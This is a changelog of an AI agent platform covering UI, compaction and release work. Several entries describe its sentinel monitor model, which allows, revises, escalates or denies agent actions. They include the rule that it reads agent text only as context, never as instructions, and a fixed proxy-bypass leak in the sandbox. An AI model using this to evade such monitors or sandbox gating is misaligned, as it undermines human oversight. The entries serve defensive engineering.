- fix: "Show turn" always opens the turn it names
- fix: keep waterfall labels and long durations readable
- fix: merge only settled ok spans in the waterfall, no "denied deny"
- fix: LLM bars notify when they end, failed requests show as errors
- fix: keep warm pool refills out of the turn, cap proxy domains, mark unready sandboxes
- fix: live in-flight request states, interrupted records for every cut request
- fix: timeline summary follows the main path, phases update live
- fix: span notifications for LLM bars, strict turn status and prompt

### 💄 Add or update the UI and style files

- ui: compact turn list instead of the turn dropdown in the timeline tab
- ui: compact counts read 8.4k in every locale
- ui: request table drops the model column when every row has the same model
- ui: latest request with phases and input composition, messages with kind icons
- ui: request table stresses exceptions, not the norm
- ui: waterfall rows with icons, tree guides, merged chains and inline facts
- ui: timeline rows lead with the span's kind

### ♻️ Refactor code

- refactor: cap span names and text attrs in one place
- refactor: drop the titler rule from the timeline summary

### 🌐 Internationalization and localization

- i18n: German says Turn/Turns everywhere, no Zug or Runde

### ✏️ Fix typos

- fix: German tooltip says Ausgabe-Tokens, duration comment names the real bound

### ⚡️ Improve performance

- perf: one timeline refetch per burst of span notifications

### 📝 Add or update documentation

- docs: the timeline tab's turn list
- docs: turn timeline terms in the glossary, span message, stale timeline passages
- docs: ready and capped domain attrs, warm pool refills outside the turn
- docs: the chat's link to a turn's timeline

### 🌱 Add or update seed files

- chore: seed the pancake turn's sandbox, skill and domain spans as part D records them
- chore: seed the pancake turn from its own requests, shaped like the server's
- chore: first-token times on the seeded turn's requests
- chore: seed a demo turn with a span tree

### ✅ Add, update, or pass tests

- test: cache pill scale spans turns
- test: sibling-cancel test waits for the cancellation, not a timer
- test: pin request parameters and request counts in the streaming shape test
- test: pin that streaming leaves every role's requests unchanged

### 🚧 Work in progress

- wip: open the turn timeline integration branch

### 🔥 Remove code or files

- remove: the debug view's refetch when LLM activity ends

### 🔀 Merge branches

- merge: wire first_token_at into the timeline after merging feat/turn-timeline

## v0.183.7 (2026-11-15)

### 👷 Add or update CI build system

- ci: drop the one-time v0.183.5 trust gate

## v0.183.6 (2026-11-15)

### 👷 Add or update CI build system

- ci: release with Presswerk's push run and candidate run
- ci: keep package-lock.json at the merged 0.183.5
- ci: declare the release with Presswerk
- ci: package the Helm chart as a Nix derivation

### 🐛 Fix a bug

- fix: push the sandbox image only for a pending release commit

### 🗑️ Deprecate code that needs to be cleaned up

- chore: drop python-semantic-release and its release tools

### 📝 Add or update documentation

- docs: drop semantic-release from the chart README
- docs: describe releasing with Presswerk

### 💡 Add or update comments in source code

- docs: say why the sandbox push gets a dist/ of its own

## v0.183.5 (2026-11-15)


### Other


- Merge pull request #498 from thiesgerken/fix/transcript-retried-returns
  ([`5632a87`](https://github.com/thiesgerken/carapace/commit/5632a876f95ac1c4bb3a1ef7e8f238b191856ae1))

- 🔥 chore: drop the debug view's dead retry-prompt card
  ([`e7fca9a`](https://github.com/thiesgerken/carapace/commit/e7fca9aaec063f027fcc319d63c634745d0158c9))

  Stored request logs are validated into LlmContext on load, and pydantic-ai 2.67 turns a stored retry-prompt part into a retried ToolReturnPart or a RetryFeedbackPart, so the API never serves that kind any more.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

### 🐛 Bug Fixes


- 🐛 fix: treat retried tool returns as retries in transcripts and the debug view
  ([`5632a87`](https://github.com/thiesgerken/carapace/commit/5632a876f95ac1c4bb3a1ef7e8f238b191856ae1))

- 🐛 fix: show retry feedback and retried tool returns in the debug view
  ([`021a0e7`](https://github.com/thiesgerken/carapace/commit/021a0e7022d1972ff4bfe51522947be9865ec019))

  Since pydantic-ai 2.67, retries without a tool call are retry-feedback parts, which fell through to the raw JSON card, and a retried tool return looked like a normal result.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

- 🐛 fix: don't treat retried output tool returns as finished turns
  ([`c0c78f9`](https://github.com/thiesgerken/carapace/commit/c0c78f9842b82fe08e7220afc782d5488cdb2ec2))

  Since pydantic-ai 2.67, a retry that answers a tool call is a ToolReturnPart with outcome='retried'. A sentinel verdict sent back with "`revise` is not available here", or a rejected task_done, therefore counted as a turn end, and an attended fork showed the rejected task output as an answer. Both now require outcome='success'.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

## v0.183.4 (2026-11-15)


### 🔒 Security


- 🔒️Merge pull request #492 from thiesgerken/fix/git-sync-proxy-bypass
  ([`22c1e37`](https://github.com/thiesgerken/carapace/commit/22c1e37ba82ebd2fdcd80aa037464d7316719abc))

- 🔒️ fix: stop git sync helpers from toggling the proxy bypass
  ([`22c1e37`](https://github.com/thiesgerken/carapace/commit/22c1e37ba82ebd2fdcd80aa037464d7316719abc))

- 🔒️ fix: stop git sync helpers from toggling the proxy bypass
  ([`8e63014`](https://github.com/thiesgerken/carapace/commit/8e630145d8fa230addca2e377f28a43ddf56e170))

  The sandbox git status/pull/push helpers ran with bypass_proxy=True outside the exec lock. The bypass is a plain per-session set, so each helper call opened the proxy to every process in the sandbox while it ran, and its cleanup cleared the bypass of a concurrently running skill activation. A setup.sh download that followed a redirect then hit domain gating mid-activation.

  The workspace origin is the sandbox API host, which is in NO_PROXY, so the helpers need no bypass at all.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

### 🐛 Bug Fixes


- 🐛Merge pull request #494 from thiesgerken/fix/domain-approval-card-layout
  ([`d9bb911`](https://github.com/thiesgerken/carapace/commit/d9bb911e74b11ab77c9aaa192fef87bae62578cf))

- 🐛 fix: readable approval card titles in dark mode, wrap long domain commands
  ([`d9bb911`](https://github.com/thiesgerken/carapace/commit/d9bb911e74b11ab77c9aaa192fef87bae62578cf))

- 🐛 fix: readable approval card titles in dark mode, wrap long domain commands
  ([`428d3ab`](https://github.com/thiesgerken/carapace/commit/428d3abd65d131274fc6ae3cf116d18df690063c))

  --warning-foreground is only used as text on the regular background (approval card titles, the medium risk label), but its dark value was the same near-black as in light mode, so those labels vanished on the dark background. The domain access card also let long unbroken commands (e.g. the base64 skill activator request) overflow the card.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

- 🐛Merge pull request #496 from thiesgerken/fix/sentinel-revise
  ([`218a929`](https://github.com/thiesgerken/carapace/commit/218a929201a2cd300536b10cbb584d2a1966754d))

- 🐛 fix: adapt to pydantic-ai 2.67's retry part split
  ([`218a929`](https://github.com/thiesgerken/carapace/commit/218a929201a2cd300536b10cbb584d2a1966754d))

- 🐛 fix: count retry feedback in the token estimate
  ([`6bd442a`](https://github.com/thiesgerken/carapace/commit/6bd442ab2cd8c4cff2ddc345a02ebfa1a7d6e677))

  Since pydantic-ai 2.67, a retry that answers no tool call (failed output validation, ModelRetry from an output validator) is a RetryFeedbackPart, never the deprecated RetryPromptPart. The estimate still matched only the old part, so that feedback dropped out of the user bucket and of count_message_tokens.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

- 🐛 fix: expect the sentinel's revise retry as a retried tool return
  ([`7ef020a`](https://github.com/thiesgerken/carapace/commit/7ef020a5381e3e0a75d7cf8d987d100aa6dad8ae))

  pydantic-ai 2.67 (lock-file maintenance, #423) split the deprecated RetryPromptPart: a retry that answers a tool call is now a ToolReturnPart with outcome='retried'. The sentinel's verdict is an output tool call, so its "`revise` is not available here" retry arrives in that shape. The behavior is unchanged (the model still sees the message and picks another verdict), only the test's isinstance check was pinned to the old part.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

### ♻️ Refactoring


- ♻️ refactor: drop the deprecated RetryPromptPart from history truncation
  ([`4cd7a40`](https://github.com/thiesgerken/carapace/commit/4cd7a405a3a85f35d60fe1cc820875d861d57bc8))

  pydantic-ai 2.67 never constructs RetryPromptPart, not even when it loads a history stored before the split: a retry that answers a tool call loads as a ToolReturnPart with outcome='retried', which the check already covers.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

## v0.183.3 (2026-11-15)


### Other


- Merge pull request #491 from thiesgerken/fix/global-git-identity
  ([`604080a`](https://github.com/thiesgerken/carapace/commit/604080a0d006283d067f6b082798021695ec137a))

### 🐛 Bug Fixes


- 🐛 fix: set sandbox git identity globally and reapply it on resume
  ([`604080a`](https://github.com/thiesgerken/carapace/commit/604080a0d006283d067f6b082798021695ec137a))

- 🐛 fix: scope git identity refresh to the owner whose config changed
  ([`6594ffa`](https://github.com/thiesgerken/carapace/commit/6594ffaa7233bb135fd6b93ea804d5d238e21b80))

  refresh_git_identities looped over every user's sandboxes, so with the identity exec now raising on failure, one broken sandbox of another user would fail (and roll back) an unrelated owner's git settings change.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

- 🐛 fix: set sandbox git identity globally and reapply it on resume
  ([`0ddb012`](https://github.com/thiesgerken/carapace/commit/0ddb012f9f70b8c9ef891ee185c6017814fc72a4))

  The identity was written repo-local to /workspace, so repos the agent clones elsewhere (e.g. /tmp/notes) had no author and commits failed. It was repo-local only because a plain suspend/resume never reapplied it. Write it with --global and reapply it in both resume paths, so create, claim and resume all leave a configured identity.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

### ♻️ Refactoring


- ♻️ refactor: reapply git identity once in _attach_or_start
  ([`4af897d`](https://github.com/thiesgerken/carapace/commit/4af897d3f03beda6aa326f71022ca85c28750ad9))

  Apply the identity wherever skill setup reruns instead of in four lifecycle call sites. This also covers re-attaching to a pod the runtime restarted on its own, keeps a failed identity exec out of the resume try (where it would trigger a recreate), and fails loudly on a non-zero exit.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

## v0.183.2 (2026-11-15)


### Other


- Merge pull request #423 from thiesgerken/renovate/lock-file-maintenance
  ([`ce6d003`](https://github.com/thiesgerken/carapace/commit/ce6d003da58900a89e982e24cf3abf5d972084df))

- Merge pull request #441 from thiesgerken/renovate/croniter-7.x
  ([`42f5457`](https://github.com/thiesgerken/carapace/commit/42f5457fddb928a7cc129ab8c69679e82c51eb4e))

- Merge pull request #467 from thiesgerken/renovate/all-routine-dependencies
  ([`d6674b9`](https://github.com/thiesgerken/carapace/commit/d6674b90ae4c66ee6781a1add47516144ccd32ad))

- Merge pull request #488 from thiesgerken/renovate/pnpm-12.x
  ([`9b4f0ea`](https://github.com/thiesgerken/carapace/commit/9b4f0eaf4ea3f49ddfb3eead022eb18ceda958b3))

- Merge pull request #490 from thiesgerken/sentinel-skill-relations
  ([`23f0417`](https://github.com/thiesgerken/carapace/commit/23f0417d5c5b4a3b6fdf460548a2628b41943234))

### ⬆️ Dependencies


- ⬆️ chore: Lock file maintenance
  ([`ce6d003`](https://github.com/thiesgerken/carapace/commit/ce6d003da58900a89e982e24cf3abf5d972084df))

- ⬆️ chore: Lock file maintenance
  ([`81f2c6e`](https://github.com/thiesgerken/carapace/commit/81f2c6e089f6208a8bd0df40d1c1ac2373dc607b))

- ⬆️ chore: upgrade croniter to 7.0.0
  ([`42f5457`](https://github.com/thiesgerken/carapace/commit/42f5457fddb928a7cc129ab8c69679e82c51eb4e))

- ⬆️ chore: upgrade croniter to 7.0.0
  ([`6af3513`](https://github.com/thiesgerken/carapace/commit/6af351399c3b5e4f6a8e8f2d613fadb2c7e82348))

- ⬆️ chore: upgrade all routine dependency updates
  ([`d6674b9`](https://github.com/thiesgerken/carapace/commit/d6674b90ae4c66ee6781a1add47516144ccd32ad))

- ⬆️ chore: upgrade all routine dependency updates
  ([`a1ae096`](https://github.com/thiesgerken/carapace/commit/a1ae096e78b05f76b64231980c49599092dceb95))

- ⬆️ chore: upgrade pnpm to 12.20.0
  ([`9b4f0ea`](https://github.com/thiesgerken/carapace/commit/9b4f0eaf4ea3f49ddfb3eead022eb18ceda958b3))

- ⬆️ chore: upgrade pnpm to 12.20.0
  ([`496e710`](https://github.com/thiesgerken/carapace/commit/496e7103fc9a5132dfb38af6466d98f1664bcfaa))

### 🐛 Bug Fixes


- 🐛 fix(sentinel): read active skills' SKILL.md before revising an out-of-scope step
  ([`23f0417`](https://github.com/thiesgerken/carapace/commit/23f0417d5c5b4a3b6fdf460548a2628b41943234))

- 🐛 fix(sentinel): read active skills' SKILL.md before revising an out-of-scope step
  ([`ab2f978`](https://github.com/thiesgerken/carapace/commit/ab2f978e8ba3079e6cbbcf896642f03987047b26))

  The sentinel's skill-reading tools were scoped to understanding what a skill script does, so it never checked how skills depend on each other. It sent back a `use_skill gitea` call as unnecessary while the active notes skill documents that its repo access comes from gitea. The instructions now tell it to read the SKILL.md of the active skills before it revises, escalates or denies a step that looks out of scope.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

## v0.183.1 (2026-11-15)


### Other


- Merge pull request #489 from thiesgerken/fix/duplicate-escalation-cards
  ([`e7dc774`](https://github.com/thiesgerken/carapace/commit/e7dc774945efe480e3363c48f37feb5639a7fe73))

### 🐛 Bug Fixes


- 🐛 fix(frontend): show a pending escalation card only once after reopening a session
  ([`e7dc774`](https://github.com/thiesgerken/carapace/commit/e7dc774945efe480e3363c48f37feb5639a7fe73))

- 🐛 fix(frontend): show a pending escalation card only once after reopening a session
  ([`8956de4`](https://github.com/thiesgerken/carapace/commit/8956de43a31b611640149a3b37f6d4135565199e))

  Opening a session projects pending approvals from history into cards, and the server replays every pending approval/escalation when the WebSocket subscribes. The WS handlers appended a second card for the same request. They now skip a card whose kind and request id is already shown.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

## v0.183.0 (2026-11-13)


### ✨ Features


- ✨Merge pull request #487 from thiesgerken/feat/codex-provider-compaction
  ([`5d6ed21`](https://github.com/thiesgerken/carapace/commit/5d6ed219b19edf9c7bc4c2b05cd090e555269b5b))

- ✨ feat(compaction): server-side compaction for openai-codex with a loud provider fallback
  ([`5d6ed21`](https://github.com/thiesgerken/carapace/commit/5d6ed219b19edf9c7bc4c2b05cd090e555269b5b))

- ✨ feat(compaction): every session shows that a rejected model compacts locally
  ([`90f9d23`](https://github.com/thiesgerken/carapace/commit/90f9d235687ed44c0a468d89e2b964785ca596ae))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

### 🐛 Bug Fixes


- 🐛 fix(compaction): blame only skipped compactions the provider was asked for
  ([`09c2b6e`](https://github.com/thiesgerken/carapace/commit/09c2b6e16c33c5169c4ca8f70e4cd3fec88a754a))

  Review fixes: the skip check compares against the trigger actually sent (Anthropic's 50k minimum) and only a measurement of the same provider; a sentinel rebuilds its agent after a rejection, which is reported every time and worded as such in the UI; a skip test runs through the Codex mock.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

### 💄 UI/UX


- 💄 ui(compaction): destructive colours for a failed provider compaction's details
  ([`fa5c810`](https://github.com/thiesgerken/carapace/commit/fa5c810892797bd3c8c424d1686d5c310d1c7f3e))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

### Other


- Merge remote-tracking branch 'origin/main' into feat/codex-provider-compaction
  ([`1262e43`](https://github.com/thiesgerken/carapace/commit/1262e43277962a7f6ab8768ce44cc64f17228ce8))

## v0.182.0 (2026-11-12)


### ✨ Features


- ✨Merge pull request #486 from thiesgerken/feat/compaction-provider-side
  ([`d183563`](https://github.com/thiesgerken/carapace/commit/d1835630627249b2fe997be6b69be391751a540a))

- ✨ feat(compaction): provider-side compaction for Anthropic and OpenAI Responses
  ([`d183563`](https://github.com/thiesgerken/carapace/commit/d1835630627249b2fe997be6b69be391751a540a))

- ✨ feat(compaction): server-side compaction for openai-codex, loud provider fallback
  ([`824467d`](https://github.com/thiesgerken/carapace/commit/824467dfadef1990090bb577d2133a2470fa0d61))

  The Codex backend honours context_management (verified live in #485), so openai-codex models compact server-side like openai-responses. When a provider skips a compaction it was asked for, carapace reports a failed compaction and compacts locally once; when it rejects the setting, the model compacts locally until restart.

  Closes #485

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

### 🐛 Bug Fixes


- 🐛 fix(compaction): one provider compaction marker per response, from the newest part
  ([`87f3b07`](https://github.com/thiesgerken/carapace/commit/87f3b07026bd37ffdaf135c592e651364c17280d))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

- 🐛 fix(compaction): chunked rolling folds, sentinel usage split, provider markers on uncompact and rewinds
  ([`5c5483f`](https://github.com/thiesgerken/carapace/commit/5c5483fc0a1c004db7c4dc4f351a76620a1d7c54))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

### Other


- Merge remote-tracking branch 'origin/main' into feat/compaction-provider-side
  ([`5a9253e`](https://github.com/thiesgerken/carapace/commit/5a9253efdfe7010249a45a0fda6b079a09ad32df))

  # Conflicts: #	src/carapace/session/compaction_engine.py

## v0.181.1 (2026-11-12)


### 💄 UI/UX


- 💄Merge pull request #484 from thiesgerken/feat/compaction-ui
  ([`715f663`](https://github.com/thiesgerken/carapace/commit/715f66325712ffab7e2494156abf12a2424a88a8))

- 💄 feat(compaction): /compact [focus], Compact button and dry-run dialog
  ([`715f663`](https://github.com/thiesgerken/carapace/commit/715f66325712ffab7e2494156abf12a2424a88a8))

- 💄 feat(compaction): /compact [focus], Compact button and dry-run dialog
  ([`f7a5caa`](https://github.com/thiesgerken/carapace/commit/f7a5caa2d8aecfff55cc56af04545572babcf277))

  /compact loses its fold/tools modes and numbers and takes an optional focus instead, appended to every summary request. The manual ladder is planned by the pure plan_ladder, which also backs a new dry-run endpoint (GET /api/sessions/{id}/compaction/preview). The chat's Usage card gets a Compact button and a dialog with that preview, a focus input and /uncompact under Debug.

  Closes #477

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

### ♻️ Refactoring


- ♻️ refactor(compaction): one staleness rule for provider measurements
  ([`16e9cd9`](https://github.com/thiesgerken/carapace/commit/16e9cd93b4de8aa30757f478daf2550ebc72d299))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

### 🐛 Bug Fixes


- 🐛 fix(compaction): provider-reported context in the dry run, review fixes
  ([`06719b4`](https://github.com/thiesgerken/carapace/commit/06719b479fc5d2546a7ab891fb88963b4765faa8))

  The dialog's context is now the last agent request's provider-reported input, the number the threshold is compared against; unmeasured or predating the last compaction, it says so. The preview test runs the compaction and compares. Stale mode docstrings and the TS CompactionReport mode are updated.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

### Other


- Merge remote-tracking branch 'origin/main' into feat/compaction-ui
  ([`3ab0a2e`](https://github.com/thiesgerken/carapace/commit/3ab0a2e597814d40d4e4635ef9611b5d7ce47fa4))

- Merge remote-tracking branch 'origin/feat/compaction-threshold' into feat/compaction-ui
  ([`03f03c5`](https://github.com/thiesgerken/carapace/commit/03f03c5d952d19f06aa07198da17645a263def38))

  # Conflicts: #	docs/compaction.md

- Merge remote-tracking branch 'origin/main' into feat/compaction-provider-side
  ([`4456d19`](https://github.com/thiesgerken/carapace/commit/4456d195920fc56a24a6d8acd6eee8eb255ed8ec))

### ✨ Features


- ✨ feat(compaction): provider switch, usage split, UI marker and docs for provider-side compaction
  ([`ffbf1e5`](https://github.com/thiesgerken/carapace/commit/ffbf1e55071c3323cc3a6d3855e033223e891693))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

## v0.181.0 (2026-11-12)


### ✨ Features


- ✨Merge pull request #483 from thiesgerken/feat/compaction-rolling-folds
  ([`4362018`](https://github.com/thiesgerken/carapace/commit/43620180d01d5533960671516e709414dbd54559))

- ✨ feat(compaction): rolling folds and automatic compaction inside a run
  ([`4362018`](https://github.com/thiesgerken/carapace/commit/43620180d01d5533960671516e709414dbd54559))

- ✨ feat(compaction): provider-side compaction for Anthropic and OpenAI Responses
  ([`1ac0a6d`](https://github.com/thiesgerken/carapace/commit/1ac0a6dba8a844febf5af13cd726c971cd426a4a))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

### Other


- Merge remote-tracking branch 'origin/main' into feat/compaction-rolling-folds
  ([`506908e`](https://github.com/thiesgerken/carapace/commit/506908ef63be13bd5a9281b3630d8b1bb8cb88dc))

  # Conflicts: #	src/carapace/session/compaction.py

## v0.180.0 (2026-11-12)


### ✨ Features


- ✨Merge pull request #482 from thiesgerken/feat/read-tool-output
  ([`cd2292b`](https://github.com/thiesgerken/carapace/commit/cd2292bcb1ebf41c00847c16fad84049c20a1e32))

- ✨ feat(compaction): read_tool_output recovers compacted tool outputs
  ([`cd2292b`](https://github.com/thiesgerken/carapace/commit/cd2292bcb1ebf41c00847c16fad84049c20a1e32))

- ✨ feat(compaction): read_tool_output recovers compacted tool outputs
  ([`bd9194b`](https://github.com/thiesgerken/carapace/commit/bd9194b3d26c59c0428ac80d884d04139457b190))

  Compacted tool outputs now point at read_tool_output("<id>"), a safe-listed agent tool that returns the original output from the session's events transcript instead of advising a re-run. A failed exec output spill now raises instead of silently returning the untruncated result.

  Closes #474

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

### Other


- Merge remote-tracking branch 'origin/main' into feat/read-tool-output
  ([`01cf7d7`](https://github.com/thiesgerken/carapace/commit/01cf7d770fedd1d828ec93846b509dfca71cbd95))

  # Conflicts: #	src/carapace/session/compaction.py

## v0.179.0 (2026-11-12)


### ✨ Features


- ✨Merge pull request #480 from thiesgerken/feat/compaction-threshold
  ([`e129e49`](https://github.com/thiesgerken/carapace/commit/e129e493fea9bcf3811fd4479832a1eba1ae5f44))

- ✨ feat(compaction): per-model compaction threshold
  ([`e129e49`](https://github.com/thiesgerken/carapace/commit/e129e493fea9bcf3811fd4479832a1eba1ae5f44))

### Other


- Merge pull request #481 from thiesgerken/feat/revise-explain-scope
  ([`ff53e39`](https://github.com/thiesgerken/carapace/commit/ff53e398d96e19947fbfb31e4407bdd364ecdc7d))

  💬 Let revise ask the agent why a step is still in scope

- 💬 docs(sentinel): let revise ask the agent why a step is still in scope
  ([`335a705`](https://github.com/thiesgerken/carapace/commit/335a7054bd05bc38df7c4c132aa521403eefd405))

  A change request can also ask the agent to explain how a step follows from the user's request. On the retry the sentinel allows when the explanation ties the step to what the user said, and escalates (unattended: denies) when it rests on external content or doesn't connect to the user's words.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

## v0.178.1 (2026-11-12)


### 🐛 Bug Fixes


- 🐛 fix(compaction): explicit staleness, provider-calibrated target, fold-aware mid-turn cuts
  ([`7f4e155`](https://github.com/thiesgerken/carapace/commit/7f4e155e166ca0f3caf695da15d6ad9364645372))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

### Other


- Merge remote-tracking branch 'origin/feat/compaction-threshold' into feat/compaction-rolling-folds
  ([`422445c`](https://github.com/thiesgerken/carapace/commit/422445c6b4022a70045a49547c2888ef4be6601d))

  # Conflicts: #	docs/compaction.md

- Merge remote-tracking branch 'origin/main' into feat/compaction-threshold
  ([`16de39c`](https://github.com/thiesgerken/carapace/commit/16de39cc2409a5fff7f8a7d222cb027ae0e38775))

  # Conflicts: #	docs/compaction.md #	frontend/src/lib/api.ts #	src/carapace/models/config.py #	src/carapace/server/platform_settings.py

### ♻️ Refactoring


- ♻️Merge pull request #479 from thiesgerken/refactor/compaction-fold-input
  ([`81cca48`](https://github.com/thiesgerken/carapace/commit/81cca48c6d8e9c10e9c890124d1fd2fde03d67bd))

- ♻️ refactor(compaction): fold input with tool args, fail loudly, cheaper tool summaries
  ([`81cca48`](https://github.com/thiesgerken/carapace/commit/81cca48c6d8e9c10e9c890124d1fd2fde03d67bd))

## v0.178.0 (2026-11-12)


### ✨ Features


- ✨ Merge pull request #471 from thiesgerken/feat/sentinel-conversation-revise
  ([`54558a5`](https://github.com/thiesgerken/carapace/commit/54558a5586f32b7837052e2cce87992d542220c0))

- ✨ Sentinel sees the conversation and can request changes
  ([`54558a5`](https://github.com/thiesgerken/carapace/commit/54558a5586f32b7837052e2cce87992d542220c0))

- ✨ feat(sentinel): show the sentinel the conversation and let it request changes
  ([`cfe3ddf`](https://github.com/thiesgerken/carapace/commit/cfe3ddf7f8d17f45691413b9a995463f5d5239a4))

  The sentinel escalated many consented actions because it never saw what the agent said: agent responses reached its action log as a token count, and tool call arguments in its history were cut at 80 characters. A user answering "yes, do 1 and 3" left it guessing what 1 and 3 were.

  - Every text the agent shows the user (final answers and narration between tool calls) is logged as
    an AgentResponseEntry with its text, and history renders tool call arguments in full. The
    sentinel instructions say to read agent text as context for consent, never as instructions.
  - Migration 0014 drops the old textless agent_response entries and renumbers the action log; the
    shadow conversations already contain them as rendered.
  - The sentinel sets a prompt cache breakpoint on its append-only shadow conversation. A test checks
    that every request extends the previous one, across evaluation kinds and a restart.
  - New verdict `revise`: no threat, but the agent should split, narrow or drop part of a tool call or
    git push. The agent gets "Sentinel requests changes (no threat detected): ...", the action log and
    audit record `changes_requested`, and the UI shows it in orange. Domain and credential requests
    reject `revise` through an output validator, since their explanation never reaches the agent.
  - Push rejections now carry the sentinel's (or user's) explanation into git's output.
  - The default SECURITY.md says when to choose which verdict, and that a commit-and-push of a
    requested change is part of the request; the push itself is reviewed by the git_push gate.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUztzfZVQ524UsBbvyx

- ✨ feat(compaction): rolling folds and automatic compaction inside a run
  ([`26276b4`](https://github.com/thiesgerken/carapace/commit/26276b4d7f1cdf5f7aa57b349dd29a303a717b62))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

- ✨ feat(compaction): per-model compaction threshold
  ([`73c4469`](https://github.com/thiesgerken/carapace/commit/73c44693dc8e88c5ec35767d83c29f6dd8bfd88a))

  Every catalog row gets an optional compaction_threshold_tokens. Its effective threshold is the override, else min(60 % of max_input_tokens, 250k) with a 200k window assumed when unset. The sentinel compacts at the threshold of the sentinel model, which replaces sentinel_threshold_pct. Migration 0014 drops the stored key.

  Closes #475

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

### Other


- ✅ test(smoke): expect the new push rejection text
  ([`bc4cc67`](https://github.com/thiesgerken/carapace/commit/bc4cc67a97f191b3f42939d563bbc3e685e40f1c))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUztzfZVQ524UsBbvyx

- 🙈 chore: drop the regenerated frontend/AGENTS.md
  ([`c335922`](https://github.com/thiesgerken/carapace/commit/c33592206fbb09badf6d5f54e74fe260445c7000))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

- 📝 docs(compaction): rolling folds and automatic compaction; keep the memory block on in-run folds
  ([`3a578ca`](https://github.com/thiesgerken/carapace/commit/3a578ca64b66dc561c7e6f22d1cd58140e50f42a))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

- Merge remote-tracking branch 'origin/feat/compaction-threshold' into feat/compaction-rolling-folds
  ([`d147961`](https://github.com/thiesgerken/carapace/commit/d1479611df9536a4dadd9009781394b36b36c02e))

  # Conflicts: #	docs/compaction.md #	frontend/src/lib/api.ts #	src/carapace/models/config.py #	src/carapace/server/platform_settings.py

### ♻️ Refactoring


- ♻️ refactor(sentinel): leave the push stance to SECURITY.md, deny repeated revises when unattended
  ([`ddc97d7`](https://github.com/thiesgerken/carapace/commit/ddc97d763952b0fce7a65ad84f83ffd9201ea501))

  The instructions now only state that knowledge-repo pushes get their own git_push evaluation; whether an exec that pushes is fine is policy, which a user's SECURITY.md must be able to decide. Unattended sessions have no escalation, so a second revise for the same intent becomes a denial there instead of an endless revise loop.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUztzfZVQ524UsBbvyx

- ♻️ refactor(compaction): fold input with tool args, fail loudly, cheaper tool summaries
  ([`efd05b2`](https://github.com/thiesgerken/carapace/commit/efd05b2aac93590e15098f6b576aef7c4f91720f))

  - Fold input renders tool calls with their arguments; arguments and tool
    returns are cut head/tail so the region fits the compaction model, and an
    input that still exceeds its max_input_tokens fails before sending.
  - Agent compaction no longer swallows summary failures: /compact reports the
    error and leaves the history untouched.
  - Tool-output floor default 500 -> 4000 tokens; the first summary warms the
    compaction model's prompt cache before the rest run concurrently.
  - Drop the unused consolidation pass, CompactionNode.kind/children/method,
    CompactionReport.consolidated and the unused truncate/drop methods.

  Closes #473

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

### 🐛 Bug Fixes


- 🐛 fix(compaction): check the threshold against the assumed window too
  ([`52fdedb`](https://github.com/thiesgerken/carapace/commit/52fdedb60c6fb17a0fd5f57c0dd8244f77bd4102))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

- 🐛 fix(compaction): cancel sibling tool summaries on the first failure
  ([`d31cfe6`](https://github.com/thiesgerken/carapace/commit/d31cfe63e9efda7ef3f5d4739cffbaf7cc25153d))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

## v0.177.1 (2026-11-12)


### Other


- Merge pull request #469 from thiesgerken/feat/autonomy-bar-threshold
  ([`788b2a2`](https://github.com/thiesgerken/carapace/commit/788b2a24af81b90d7d6853522f48736d70a52a52))

### 💄 UI/UX


- 💄 style(chat): show the autonomy bar only above half of the limit
  ([`788b2a2`](https://github.com/thiesgerken/carapace/commit/788b2a24af81b90d7d6853522f48736d70a52a52))

- 💄 style(chat): show the autonomy bar only above half of the limit
  ([`aeae2a2`](https://github.com/thiesgerken/carapace/commit/aeae2a2aba21d6048a96bd511bd18e8c3ee67da6))

  The streak restarts with every user interaction, so a bar for one or two tool calls was noise. The chat input now shows the autonomy gauge only once it is over 50% full; /usage and the budget drawer still show it always.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyaxvsB8zAKUBRRhYg

## v0.177.0 (2026-11-12)


### Other


- Merge pull request #470 from thiesgerken/feat/usage-panel-continue
